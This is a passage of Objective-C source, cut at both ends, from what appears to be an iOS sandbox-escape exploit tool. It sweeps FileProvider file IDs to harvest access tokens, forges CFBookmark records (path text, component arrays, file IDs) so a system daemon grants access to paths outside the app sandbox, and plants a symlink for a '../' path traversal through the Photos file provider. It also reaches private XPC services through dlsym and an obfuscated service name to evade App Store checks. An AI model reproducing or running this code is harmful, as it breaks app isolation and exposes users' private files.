    if ([NSThread isMainThread])
        return @{ @"ok": @NO, @"stage": @"main-thread", @"error": @"sweep must run off the main thread" };
    if (!gConn || gConnDead) hd_connect();
    if (!gConn) return @{ @"ok": @NO, @"error": @"not connected" };
    if (to < from) { unsigned long long t = to; to = from; from = t; }
    if (to - from > 511) to = from + 511;   // one call stays bounded

    NSMutableArray *hits = [NSMutableArray array];
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    for (unsigned long long i = from; i <= to; i++) {
        NSDictionary *r = ProbeProviderItem(@"com.apple.FileProvider.LocalStorage", @"",
                                            [NSString stringWithFormat:@"fid=%llu", i]);
        if (![r[@"state"] isEqualToString:@"granted"]) continue;
        NSString *p = r[@"path"];
        if (!p.length || [seen containsObject:p]) continue;
        [seen addObject:p];
        [hits addObject:@{ @"fid": @(i), @"path": p,
                           @"tokenClass": r[@"tokenClass"] ?: @"none",
                           @"tokenBytes": r[@"tokenBytes"] ?: @0,
                           @"openable": @(VerifyOpenable(p)) }];
    }
    return @{ @"ok": @YES, @"from": @(from), @"to": @(to), @"hits": hits };
}

#pragma mark - workarounds

/// Every TOC key in a bookmark, in chain order. BMKeyOffset answers one key; forging
/// needs to know them all before it can tell a path record from a volume record.
static NSArray<NSNumber *> *BMKeys(NSData *bm) {
    NSMutableArray<NSNumber *> *keys = [NSMutableArray array];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return keys;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            if (!ok) break;
            [keys addObject:@(k)];
        }
        tocOff = next;
    }
    return keys;
}

NSDictionary *hd_bookmark_dump(NSString *path) {
    NSString *canonical = NormalizedPrivatePath(path);
    if (!canonical.length) return @{ @"ok": @NO, @"error": @"need a path" };
    NSString *err = nil;
    NSData *bm = BookmarkFor(canonical, &err);
    if (!bm.length) return @{ @"ok": @NO, @"error": err ?: @"bookmark failed" };
    NSMutableArray *records = [NSMutableArray array];
    for (NSNumber *k in BMKeys(bm)) {
        uint32_t type = 0;
        NSData *rec = BMRecordFor(bm, k.unsignedIntValue, &type);
        if (!rec) continue;
        NSString *text = [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding];
        [records addObject:@{ @"key": k, @"type": @(type), @"len": @(rec.length),
                              @"text": text ?: @"",
                              @"preview": TokenPreview(rec) }];
    }
    return @{ @"ok": @YES, @"path": canonical, @"bytes": @(bm.length), @"records": records };
}

/// Resolve, consume, and report — the shared verdict for every workaround attempt.
static NSDictionary *AttemptBookmark(NSData *bm, NSString *target) {
    if (!bm.length) return @{ @"state": @"error", @"error": @"no bookmark" };
    NSString *resolved = nil, *err = nil;
    NSData *scope = nil;
    if (!HDResolveBookmark(bm, &resolved, &scope, 4.0, &err))
        return @{ @"state": @"refused", @"resolved": resolved ?: @"",
                  @"error": err ?: @"no token" };
    int64_t handle = ConsumeScope(scope);
    return @{ @"state": @"granted", @"resolved": resolved ?: @"",
              @"tokenClass": TokenClass(scope), @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"targetOpenable": @(VerifyOpenable(target)),
              @"resolvedOpenable": @(resolved.length ? VerifyOpenable(resolved) : NO) };
}

NSDictionary *hd_probe_forged_bookmark(NSString *target) {
    NSString *canonical = NormalizedPrivatePath(target);
    if (!canonical.length || ![canonical hasPrefix:@"/"])
        return @{ @"ok": @NO, @"error": @"need an absolute path" };
    if ([NSThread isMainThread])
        return @{ @"ok": @NO, @"error": @"probe must run off the main thread" };
    if (!gConn || gConnDead) hd_connect();
    // No early return when the channel is down: building the bookmark is local, so the
    // blob can still be dumped, and each attempt then reports "no connection" itself.

    // Bookmark a path the app can already open. Home root is a poor base: it is often
    // not openable, and asking the ladder for it is what wedges the provider, so the
    // forge would die before it ever touched the blob. Media usually still has a token
    // from earlier browsing.
    NSArray *bases = @[@"/private/var/mobile/Media",
                       @"/private/var/mobile/Library",
                       @"/private/var/mobile"];
    NSString *base = nil;
    for (NSString *b in bases) {
        if (VerifyOpenable(b)) { base = b; break; }
    }
    NSMutableArray *grantErrors = [NSMutableArray array];
    for (NSString *b in bases) {
        if (base) break;
        NSDictionary *g = HDGrantEngine(b);
        if ([g[@"ok"] boolValue]) { base = b; break; }
        [grantErrors addObject:[NSString stringWithFormat:@"%@: %@", b,
                                g[@"error"] ?: @"refused"]];
    }
    if (!base.length)
        return @{ @"ok": @NO, @"stage": @"grant-base",
                  @"error": grantErrors.count
                      ? [grantErrors componentsJoinedByString:@" | "]
                      : @"no base path openable" };

    NSString *bmErr = nil;
    NSData *bm = BookmarkFor(base, &bmErr);
    if (!bm.length)
        return @{ @"ok": @NO, @"stage": @"bookmark-base", @"base": base,
                  @"error": bmErr ?: @"bookmark failed" };

    NSMutableArray *records = [NSMutableArray array], *pathKeys = [NSMutableArray array];
    for (NSNumber *k in BMKeys(bm)) {
        uint32_t type = 0;
        NSData *rec = BMRecordFor(bm, k.unsignedIntValue, &type);
        if (!rec) continue;
        NSString *text = [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding];
        [records addObject:@{ @"key": k, @"type": @(type), @"len": @(rec.length),
                              @"text": text ?: @"", @"preview": TokenPreview(rec) }];
        if (text.length && ([text containsString:@"mobile"] ||
                            [text containsString:@"Media"])) [pathKeys addObject:k];
    }

    NSString *relBase = [base substringFromIndex:1];
    NSString *relTarget = [canonical substringFromIndex:1];
    NSMutableDictionary *recordType = [NSMutableDictionary dictionary];
    NSMutableDictionary *recordText = [NSMutableDictionary dictionary];
    for (NSNumber *k in pathKeys) {
        uint32_t rt = 0;
        NSData *rec = BMRecordFor(bm, k.unsignedIntValue, &rt);
        if (!rec) continue;
        recordType[k] = @(rt);
        recordText[k] = [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] ?: @"";
    }

    // Every spelling worth trying for one record: absolute, volume-relative, the base
    // path substituted for the target (keeps any suffix the record carries), and a bare
    // component swap for blobs that store only the final component.
    NSMutableArray *(^variants)(NSString *) = ^NSMutableArray *(NSString *text) {
        NSMutableArray *v = [NSMutableArray arrayWithObjects:canonical, relTarget, @"containers", nil];
        if (text.length && [text containsString:relBase])
            [v addObject:[text stringByReplacingOccurrencesOfString:relBase withString:relTarget]];
        if (text.length && [text containsString:base])
            [v addObject:[text stringByReplacingOccurrencesOfString:base withString:canonical]];
        if (text.length && [text containsString:@"mobile"])
            [v addObject:[text stringByReplacingOccurrencesOfString:@"mobile" withString:@"containers"]];
        [v removeObject:text];
        NSMutableArray *out = [NSMutableArray array];
        for (NSString *s in v) {
            if (s.length && ![out containsObject:s]) [out addObject:s];
        }
        return out;
    };

    NSMutableArray *attempts = [NSMutableArray array];
    // Control: a rebuild with no replacements. Every negative result below only means
    // something if a byte-preserving rebuild still resolves to the same URL; if this
    // fails, the container rewrite itself is what the daemon rejects.
    NSString *noopErr = nil;
    NSData *noop = RebuildLeaves(bm, @{}, @{}, &noopErr);
    if (noop) {
        NSMutableDictionary *a = [AttemptBookmark(noop, canonical) mutableCopy];
        a[@"key"] = @(-9);
        a[@"candidate"] = @"control: no-op rebuild";
        [attempts addObject:a];
    } else {
        [attempts addObject:@{ @"key": @(-9), @"candidate": @"control: no-op rebuild",
                               @"state": @"error", @"error": noopErr ?: @"rebuild failed" }];
    }
    for (NSNumber *k in pathKeys) {
        uint32_t type = [recordType[k] unsignedIntValue];
        for (NSString *cand in variants(recordText[k] ?: @"")) {
            NSString *err = nil;
            NSData *forged = RebuildWithKey(bm, k.unsignedIntValue,
                                            [cand dataUsingEncoding:NSUTF8StringEncoding],
                                            type, NO, &err);
            if (!forged) {
                [attempts addObject:@{ @"key": k, @"candidate": cand,
                                       @"state": @"error", @"error": err ?: @"rebuild failed" }];
                continue;
            }
            NSMutableDictionary *a = [AttemptBookmark(forged, canonical) mutableCopy];
            a[@"key"] = k;
            a[@"candidate"] = cand;
            [attempts addObject:a];
        }
    }
    // A bookmark can carry the path twice (volume-relative and absolute); rewriting
    // only one of them leaves the pair inconsistent, so one pass rewrites all of them
    // with the spelling each record appears to want.
    if (pathKeys.count > 1) {
        NSData *cur = bm;
        NSString *err = nil;
        for (NSNumber *k in pathKeys) {
            NSString *text = recordText[k] ?: @"";
            NSString *rep = relTarget;
            if ([text containsString:relBase])
                rep = [text stringByReplacingOccurrencesOfString:relBase withString:relTarget];
            else if ([text hasPrefix:@"/"])
                rep = canonical;
            else if ([text isEqualToString:@"mobile"])
                rep = @"containers";
            cur = RebuildWithKey(cur, k.unsignedIntValue,
                                 [rep dataUsingEncoding:NSUTF8StringEncoding],
                                 [recordType[k] unsignedIntValue], NO, &err);
            if (!cur) break;
        }
        if (!cur) {
            [attempts addObject:@{ @"key": @(-1), @"candidate": @"all path records",
                                   @"state": @"error", @"error": err ?: @"rebuild failed" }];
        } else {
            NSMutableDictionary *a = [AttemptBookmark(cur, canonical) mutableCopy];
            a[@"key"] = @(-1);
            a[@"candidate"] = @"all path records";
            [attempts addObject:a];
        }
    }

    // The URL a slim bookmark resolves lives in array records (0x1004/0x1005): each is
    // a list of child offsets, one string record per path component. No TOC key reaches
    // those children, which is why rewriting the TOC text changed nothing — the daemon
    // kept resolving the same URL. Walk the children and rewrite the components.
    NSMutableArray *childrenDump = [NSMutableArray array];
    NSMutableArray *leafCandidates = [NSMutableArray array];
    NSMutableSet *seenOffsets = [NSMutableSet set];
    for (NSDictionary *ent in BMTOCEntries(bm)) {
        uint32_t off = [ent[@"off"] unsignedIntValue];
        if ([seenOffsets containsObject:@(off)]) continue;
        NSArray *kids = BMChildren(bm, off);
        if (!kids.count) continue;
        [seenOffsets addObject:@(off)];
        NSMutableArray *dump = [NSMutableArray array];
        for (NSNumber *c in kids) {
            uint32_t ct = 0;
            BOOL cok = NO;
            NSData *crec = BMRecordAt(bm, c.unsignedIntValue, &ct, &cok);
            if (!cok) {
                [dump addObject:@{ @"off": c, @"error": @"unreadable" }];
                continue;
            }
            NSString *txt = [[NSString alloc] initWithData:crec encoding:NSUTF8StringEncoding];
            [dump addObject:@{ @"off": c, @"type": @(ct), @"len": @(crec.length),
                               @"text": txt ?: @"", @"preview": TokenPreview(crec) }];
            if (txt.length && ([txt containsString:@"mobile"] ||
                               [txt containsString:@"Media"]))
                [leafCandidates addObject:@{ @"off": c, @"type": @(ct),
                                             @"text": txt, @"key": ent[@"key"] }];
        }
        [childrenDump addObject:@{ @"key": ent[@"key"], @"off": @(off),
                                   @"children": dump }];
    }

    for (NSDictionary *leaf in leafCandidates) {
        uint32_t off = [leaf[@"off"] unsignedIntValue];
        uint32_t type = [leaf[@"type"] unsignedIntValue];
        for (NSString *cand in variants(leaf[@"text"] ?: @"")) {
            NSString *err = nil;
            NSData *forged =
                RebuildLeaves(bm, @{ @(off): [cand dataUsingEncoding:NSUTF8StringEncoding] },
                              @{ @(off): @(type) }, &err);
            if (!forged) {
                [attempts addObject:@{ @"key": leaf[@"key"], @"child": @(off),
                                       @"candidate": cand, @"state": @"error",
                                       @"error": err ?: @"rebuild failed" }];
                continue;
            }
            NSMutableDictionary *a = [AttemptBookmark(forged, canonical) mutableCopy];
            a[@"key"] = leaf[@"key"];
            a[@"child"] = @(off);
            a[@"candidate"] = cand;
            [attempts addObject:a];
        }
    }
    // One pass over every component, because mobile and Media must change together:
    // private/var/mobile/Media -> private/var/containers/.
    if (leafCandidates.count) {
        NSMutableDictionary *repl = [NSMutableDictionary dictionary];
        NSMutableDictionary *types = [NSMutableDictionary dictionary];
        for (NSDictionary *leaf in leafCandidates) {
            uint32_t off = [leaf[@"off"] unsignedIntValue];
            NSString *txt = leaf[@"text"] ?: @"";
            NSString *rep = txt;
            if ([txt isEqualToString:@"mobile"]) rep = @"containers";
            else if ([txt isEqualToString:@"Media"]) rep = @"";
            else if (txt.length && [txt containsString:relBase])
                rep = [txt stringByReplacingOccurrencesOfString:relBase withString:relTarget];
            else if (txt.length && [txt containsString:@"mobile"])
                rep = [txt stringByReplacingOccurrencesOfString:@"mobile" withString:@"containers"];
            repl[@(off)] = [rep dataUsingEncoding:NSUTF8StringEncoding];
            types[@(off)] = leaf[@"type"];
        }
        NSString *err = nil;
        NSData *forged = RebuildLeaves(bm, repl, types, &err);
        if (!forged) {
            [attempts addObject:@{ @"key": @(-2), @"candidate": @"all component records",
                                   @"state": @"error", @"error": err ?: @"rebuild failed" }];
        } else {
            NSMutableDictionary *a = [AttemptBookmark(forged, canonical) mutableCopy];
            a[@"key"] = @(-2);
            a[@"candidate"] = @"all component records";
            [attempts addObject:a];
        }
    }
    // CFBookmark tracks the item by file ID, not by its path text: 0x2012 (8 B) is the
    // file ID and 0x2013 (8 B) the volume it belongs to, while 0x2002/0x2005 are only a
    // cached rendering of it. That is why every path edit above resolved straight back
    // to Media: the ID still named Media. Point the ID at the target's inode instead.
    uint64_t baseIno = 0, targetIno = 0, idRec = 0;
    struct stat sb;
    if (stat(base.fileSystemRepresentation, &sb) == 0) baseIno = (uint64_t)sb.st_ino;
    if (stat(canonical.fileSystemRepresentation, &sb) == 0) targetIno = (uint64_t)sb.st_ino;
    uint32_t idType = 0;
    NSData *idData = BMRecordFor(bm, 0x2012, &idType);
    if (idData.length >= 8) memcpy(&idRec, idData.bytes, sizeof(idRec));

    if (targetIno) {
        uint8_t le[8];
        for (int i = 0; i < 8; i++) le[i] = (uint8_t)(targetIno >> (8 * i));
        NSData *idBytes = [NSData dataWithBytes:le length:sizeof(le)];
        NSString *idErr = nil;
        NSData *withId = RebuildWithKey(bm, 0x2012, idBytes, idType ?: 0x0304, NO, &idErr);
        if (!withId) {
            [attempts addObject:@{ @"key": @(0x2012), @"candidate": @"file ID",
                                   @"state": @"error", @"error": idErr ?: @"rebuild failed" }];
        } else {
            NSString *label = [NSString stringWithFormat:@"file ID 0x%llx", targetIno];
            NSMutableDictionary *a = [AttemptBookmark(withId, canonical) mutableCopy];
            a[@"key"] = @(0x2012);
            a[@"candidate"] = label;
            [attempts addObject:a];

            NSData *withPath = RebuildWithKey(withId, 0x2002,
                                              [relTarget dataUsingEncoding:NSUTF8StringEncoding],
                                              0x0101, NO, nil);
            NSString *url = [NSString stringWithFormat:@"file://%@/", canonical];
            if (withPath)
                withPath = RebuildWithKey(withPath, 0x2005,
                                          [url dataUsingEncoding:NSUTF8StringEncoding],
                                          0x0901, NO, nil);
            if (withPath) {
                NSMutableDictionary *b = [AttemptBookmark(withPath, canonical) mutableCopy];
                b[@"key"] = @(0x2012);
                b[@"candidate"] = [label stringByAppendingString:@" + path text"];
                [attempts addObject:b];
            }
        }
    }

    // The blob carries the same record three times (one per TOC table), and
    // RebuildWithKey replaces the first match only. Every edit so far therefore left
    // unchanged copies behind, and the resolver kept reading one of those. Rewrite every
    // copy of the path text, with and without the file ID, in one pass.
    NSArray *toc = BMTOCEntries(bm);
    NSMutableArray *idOffsets = [NSMutableArray array];
    for (NSDictionary *ent in toc)
        if ([ent[@"key"] unsignedIntValue] == 0x2012)
            [idOffsets addObject:ent[@"off"]];

    NSString *absURL = [NSString stringWithFormat:@"file://%@/", canonical];
    for (NSUInteger pass = 0; pass < 2; pass++) {
        BOOL withId2 = (pass == 1);
        if (withId2 && !targetIno) continue;
        NSMutableDictionary *repl2 = [NSMutableDictionary dictionary];
        NSMutableDictionary *types2 = [NSMutableDictionary dictionary];
        for (NSDictionary *ent in toc) {
            uint32_t k = [ent[@"key"] unsignedIntValue];
            NSNumber *off = ent[@"off"];
            NSData *payload = nil;
            uint32_t t = 0;
            if (k == 0x2002) {
                payload = [canonical dataUsingEncoding:NSUTF8StringEncoding]; t = 0x0101;
            } else if (k == 0x2005) {
                payload = [absURL dataUsingEncoding:NSUTF8StringEncoding]; t = 0x0901;
            } else if (k == 0x2012 && withId2) {
                uint8_t l2[8];
                for (int i = 0; i < 8; i++) l2[i] = (uint8_t)(targetIno >> (8 * i));
                payload = [NSData dataWithBytes:l2 length:sizeof(l2)]; t = 0x0304;
            }
            if (!payload) continue;
            repl2[off] = payload;
            types2[off] = @(t);
        }
        if (!repl2.count) continue;
        NSString *copyErr = nil;
        NSData *all = RebuildLeaves(bm, repl2, types2, &copyErr);
        if (!all) {
            [attempts addObject:@{ @"key": @(-4 - (NSInteger)pass),
                                   @"candidate": withId2 ? @"every copy + file ID"
                                                         : @"every path copy",
                                   @"state": @"error",
                                   @"error": copyErr ?: @"rebuild failed" }];
            continue;
        }
        NSMutableDictionary *a = [AttemptBookmark(all, canonical) mutableCopy];
        a[@"key"] = @(-4 - (NSInteger)pass);
        a[@"candidate"] = withId2 ? @"every copy + file ID" : @"every path copy";
        [attempts addObject:a];
    }

    // Coherent pass: every copy of the path text and every 0x1004 component rewritten
    // together, so nothing in the blob still says Media. Alone this cannot be told
    // apart from "the resolver ignores the blob", so the same pass runs for a path the
    // provider can already reach (Library, same four components) as a control. If the
    // control resolves to Library, forging works and a containers EPERM means the
    // provider's sandbox refuses; if the control still resolves to Media, resolution
    // never reads what we can edit.
    NSData *(^coherent)(NSString *, NSDictionary *, NSString **) =
        ^NSData *(NSString *dest, NSDictionary *compMap, NSString **outErr) {
        NSMutableDictionary *repl = [NSMutableDictionary dictionary];
        NSMutableDictionary *tys = [NSMutableDictionary dictionary];
        NSString *u = [NSString stringWithFormat:@"file://%@/", dest];
        for (NSDictionary *ent in toc) {
            uint32_t k = [ent[@"key"] unsignedIntValue];
            NSData *p = nil;
            uint32_t t = 0;
            if (k == 0x2002) { p = [dest dataUsingEncoding:NSUTF8StringEncoding]; t = 0x0101; }
            else if (k == 0x2005) { p = [u dataUsingEncoding:NSUTF8StringEncoding]; t = 0x0901; }
            if (!p) continue;
            repl[ent[@"off"]] = p;
            tys[ent[@"off"]] = @(t);
        }
        for (NSDictionary *leaf in leafCandidates) {
            NSString *txt = leaf[@"text"] ?: @"";
            NSString *rep = compMap[txt];
            if (!rep) continue;
            repl[leaf[@"off"]] = [rep dataUsingEncoding:NSUTF8StringEncoding];
            tys[leaf[@"off"]] = leaf[@"type"];
        }
        return RebuildLeaves(bm, repl, tys, outErr);
    };
    NSArray *coherentRuns = @[
        @[ @"/private/var/mobile/Library", @{ @"Media": @"Library" },
           @(-6), @"control: Library" ],
        @[ canonical, @{ @"mobile": @"containers", @"Media": @"" },
           @(-7), @"coherent: containers" ],
        @[ canonical, @{ @"mobile": @"containers", @"Media": @"." },
           @(-8), @"coherent: containers/." ],
    ];
    for (NSArray *run in coherentRuns) {
        NSString *err = nil;
        NSData *f = coherent(run[0], run[1], &err);
        if (!f) {
            [attempts addObject:@{ @"key": run[2], @"candidate": run[3],
                                   @"state": @"error", @"error": err ?: @"rebuild failed" }];
            continue;
        }
        NSMutableDictionary *a = [AttemptBookmark(f, canonical) mutableCopy];
        a[@"key"] = run[2];
        a[@"candidate"] = run[3];
        [attempts addObject:a];
    }

    // Last resort: drop the file-ID arrays so resolution has to fall back to the path
    // text records, which this time are rewritten to the target.
    NSData *dropped = RebuildWithKey(bm, 0x1004, nil, 0, YES, nil);
    if (dropped) dropped = RebuildWithKey(dropped, 0x1005, nil, 0, YES, nil);
    for (NSString *cand in dropped ? @[relTarget, canonical] : @[]) {
        NSData *d2 = RebuildWithKey(dropped, 0x2002,
                                    [cand dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, nil);
        if (!d2) continue;
        NSString *url = [NSString stringWithFormat:@"file://%@/", canonical];
        d2 = RebuildWithKey(d2, 0x2005, [url dataUsingEncoding:NSUTF8StringEncoding],
                            0x0901, NO, nil);
        if (!d2) continue;
        NSMutableDictionary *a = [AttemptBookmark(d2, canonical) mutableCopy];
        a[@"key"] = @(-3);
        a[@"candidate"] = cand;
        [attempts addObject:a];
    }

    // Which ID namespace the blob uses: 0x2012 is not st_ino on this build, so ask the
    // volume both what the blob's ID names and what each path's object ID actually is.
    NSDictionary *idProbe = @{
        @"base": HDProbeFileID(base),
        @"target": HDProbeFileID(canonical),
        @"recordIDPath": HDObjectPath(idRec),
        @"baseInoPath": HDObjectPath(baseIno),
        @"targetInoPath": HDObjectPath(targetIno),
    };

    BOOL won = VerifyOpenable(canonical);
    return @{ @"ok": @(won), @"target": canonical, @"base": base,
              @"records": records, @"pathKeys": pathKeys,
              @"children": childrenDump, @"attempts": attempts, @"idProbe": idProbe,
              @"idRecord": @(idRec), @"baseIno": @(baseIno), @"targetIno": @(targetIno),
              @"idOffsets": idOffsets, @"tocEntries": @(toc.count),
              @"openableAfter": @(won),
              @"error": won ? @"" : @"no forged bookmark made the target openable" };
}

/// A symlink inside Media points outside the provider root. Resolution may follow it
/// (NSURL bookmark resolution and the provider both normally do), and if it does, the
/// wrapper names the target — which is the whole game. The link is always removed.
NSDictionary *hd_probe_symlink(NSString *target) {
    NSString *canonical = NormalizedPrivatePath(target);
    if (!canonical.length || ![canonical hasPrefix:@"/"])
        return @{ @"ok": @NO, @"error": @"need an absolute path" };
    if ([NSThread isMainThread])
        return @{ @"ok": @NO, @"error": @"probe must run off the main thread" };
    if (!gConn || gConnDead) hd_connect();
    if (!gConn) return @{ @"ok": @NO, @"error": @"not connected" };

    NSString *media = @"/private/var/mobile/Media";
    if (!VerifyOpenable(media)) {
        NSDictionary *g = HDGrantEngine(media);
        if (![g[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"grant-media",
                      @"error": g[@"error"] ?: @"Media not granted" };
    }

    NSString *link = [media stringByAppendingFormat:@"/.hdprobe-%d", getpid()];
    unlink(link.fileSystemRepresentation);
    if (symlink(canonical.fileSystemRepresentation, link.fileSystemRepresentation) != 0)
        return IOFailure(@"symlink", link, errno);

    NSMutableDictionary *routes = [NSMutableDictionary dictionary];

    NSString *bmErr = nil;
    NSData *bm = BookmarkFor(link, &bmErr);
    NSMutableDictionary *pl = bm.length
        ? [AttemptBookmark(bm, canonical) mutableCopy]
        : [@{ @"state": @"error", @"error": bmErr ?: @"bookmark failed" } mutableCopy];
    pl[@"linkOpenable"] = @(VerifyOpenable(link));
    routes[@"plain"] = pl;

    NSString *item = [@"../../../../../Media"
                      stringByAppendingString:[link substringFromIndex:media.length]];
    NSMutableDictionary *ph =
        [(ProbeProviderItem(@"com.apple.mobileslideshow.PhotosFileProvider", @"", item) ?: @{})
         mutableCopy];
    ph[@"item"] = item;
    ph[@"targetOpenable"] = @(VerifyOpenable(canonical));
    ph[@"linkOpenable"] = @(VerifyOpenable(link));
    routes[@"photos"] = ph;

    struct stat st = {0};
    if (lstat(link.fileSystemRepresentation, &st) == 0 && st.st_ino > 0) {
        NSMutableDictionary *fd =
            [(ProbeProviderItem(@"com.apple.FileProvider.LocalStorage", @"",
                                [NSString stringWithFormat:@"fid=%llu", (unsigned long long)st.st_ino])
              ?: @{}) mutableCopy];
        fd[@"fid"] = @((unsigned long long)st.st_ino);
        fd[@"targetOpenable"] = @(VerifyOpenable(canonical));
        fd[@"linkOpenable"] = @(VerifyOpenable(link));
        routes[@"fid"] = fd;
    } else {
        routes[@"fid"] = @{ @"state": @"skip", @"error": @"cannot lstat the link" };
    }

    unlink(link.fileSystemRepresentation);

    BOOL won = VerifyOpenable(canonical);
    return @{ @"ok": @(won), @"target": canonical, @"link": link,
              @"wasRemoved": @(access(link.fileSystemRepresentation, F_OK) != 0),
              @"routes": routes, @"openableAfter": @(won),
              @"error": won ? @"" : @"following the symlink did not unlock the target" };
}

#pragma mark - diagnostics

extern mach_port_t bootstrap_port;
extern kern_return_t bootstrap_look_up2(mach_port_t bp, const char *service_name,
                                        mach_port_t *sp, pid_t target_pid,
                                        uint64_t flags, uint8_t type);

/// Establish a bare libxpc connection, SEND a message, and watch for the peer pid.
/// A bare connection does not spawn an on-demand daemon: launchd only starts it when
/// the first message is actually sent. Polling pid without sending therefore proved
/// nothing. This sends an empty dictionary and samples the peer for 8s so we can see
/// launchd spawn it, or spawn it and lose it, or never spawn it at all.
/// All libxpc symbols are marked unavailable on iOS (App Store rule, not a runtime
/// restriction), so they are resolved with dlsym instead of referenced directly.
typedef xpc_connection_t (*HDXPCreateMachFn)(const char *, dispatch_queue_t, uint64_t);
typedef pid_t (*HDXPGetPidFn)(xpc_connection_t);
typedef xpc_object_t (*HDXPCDictCreateFn)(const char **, xpc_object_t *, size_t);
typedef void (*HDXPCSendFn)(xpc_connection_t, xpc_object_t);
typedef void (*HDXPCReleaseFn)(xpc_object_t);

static NSString *XPCProbe(NSString *service, BOOL sendPing) {
    static HDXPCreateMachFn createFn;
    static HDXPGetPidFn pidFn;
    static HDXPCDictCreateFn dictFn;
    static HDXPCSendFn sendFn;
    static HDXPCReleaseFn releaseFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        createFn  = (HDXPCreateMachFn)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
        pidFn     = (HDXPGetPidFn)dlsym(RTLD_DEFAULT, "xpc_connection_get_pid");
        dictFn    = (HDXPCDictCreateFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_create");
        sendFn    = (HDXPCSendFn)dlsym(RTLD_DEFAULT, "xpc_connection_send_message");
        releaseFn = (HDXPCReleaseFn)dlsym(RTLD_DEFAULT, "xpc_release");
    });
    if (!createFn || !pidFn) return @"libxpc symbols missing";
    __block BOOL invalid = NO;
    xpc_connection_t c = createFn(service.UTF8String, NULL, 0);
    if (!c) return @"create returned NULL";
    xpc_connection_set_event_handler(c, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INVALID) invalid = YES;
    });
    xpc_connection_resume(c);
    BOOL sent = NO;
    if (sendPing && dictFn && sendFn) {
        xpc_object_t d = dictFn(NULL, NULL, 0);
        if (d) {
            sendFn(c, d);
            sent = YES;
            if (releaseFn) releaseFn(d);
        }
    }
    int64_t firstPid = -1, finalPid = -1;
    int invalidAt = -1;
    for (int i = 0; i < 60; i++) {            // 6s at 100ms
        pid_t p = pidFn(c);
        finalPid = p;
        if (p > 0 && firstPid < 0) firstPid = p;
        if (invalid) { invalidAt = i; break; }
        usleep(100 * 1000);
    }
    BOOL wasInvalid = invalid;   // snapshot before cancel: cancel itself can invalidate
    xpc_connection_cancel(c);
    return [NSString stringWithFormat:@"peer pid=%lld firstPid=%lld invalid=%d at=%.1fs sent=%d",
            finalPid, firstPid, wasInvalid ? 1 : 0, invalidAt < 0 ? 6.0 : invalidAt / 10.0,
            sent ? 1 : 0];
}

/// Resolve a bookmark of our own Documents folder on a fresh connection, with no
/// harness control call in front of it. This isolates the two ways the daemon can
/// kill a connection: rejecting the NSXPC handshake, or invalidating it because a
/// selector (the control) is not in its exported interface. options 0x1000 is
/// NSXPCConnectionPrivileged. useLocal picks our own protocol declaration instead
/// of the framework's — M7C10 falls back to that when the daemon rejects the real
/// interface's reply class set.
static NSString *ProbeResolveAttempt(BOOL useLocal, unsigned long options,
                                     NSString **evtOut, long *codeOut) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                          NSUserDomainMask, YES) firstObject];
    NSData *bm = docs ? [[NSURL fileURLWithPath:docs] bookmarkDataWithOptions:0
                                             includingResourceValuesForKeys:nil
                                                              relativeToURL:nil error:NULL] : nil;
    if (!bm.length) return @"no local bookmark";
    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) return @"NSXPCConnection absent";
    OBF_XPC_SVC(_xsvc2);
    id conn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                    withObject:[NSString stringWithUTF8String:_xsvc2]
                                    withObject:@(options)];
    if (!conn) return @"create failed";
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = (!useLocal && real)
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    AllowWrapperClass(iface);
    [conn setRemoteObjectInterface:iface];
    __block NSString *evt = nil;
    __block long code = 0;
    [conn setInterruptionHandler:^{ evt = @"interrupted"; }];
    [conn setInvalidationHandler:^{ evt = @"invalidated"; }];
    [conn resume];
    id proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        code = (long)e.code;
        evt = [NSString stringWithFormat:@"proxy %@ %ld", e.domain, (long)e.code];
    }];
    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    BOOL ok = ResolveOnceTimeoutOnProxy(proxy, bm, &u, &sc, &err, 8);
    [conn invalidate];
    if (evtOut) *evtOut = evt;
    if (codeOut) *codeOut = code;
    if (ok)
        return [NSString stringWithFormat:@"token %luB url=%@", (unsigned long)sc.length, u ?: @"-"];
    return [NSString stringWithFormat:@"failed: %@ (evt=%@)", err ?: @"?", evt ?: @"-"];

}

/// Retry ladder from M7C10: real protocol, then a fresh connection after 150 ms if
/// the first died with 4097, then the local protocol declaration.
static NSString *ProbeWithRetry(unsigned long options) {
    NSString *evt = nil;
    long code = 0;
    NSString *r = ProbeResolveAttempt(NO, options, &evt, &code);
    if ([r hasPrefix:@"token"]) return [r stringByAppendingString:@" [real]"];
    if (code != 4097) return r;

    usleep(150 * 1000);
    evt = nil;
    code = 0;
    NSString *r2 = ProbeResolveAttempt(NO, options, &evt, &code);
    if ([r2 hasPrefix:@"token"]) return [r2 stringByAppendingString:@" [real, retry]"];

    evt = nil;
    code = 0;
    NSString *r3 = ProbeResolveAttempt(YES, options, &evt, &code);
    if ([r3 hasPrefix:@"token"]) return [r3 stringByAppendingString:@" [local protocol]"];
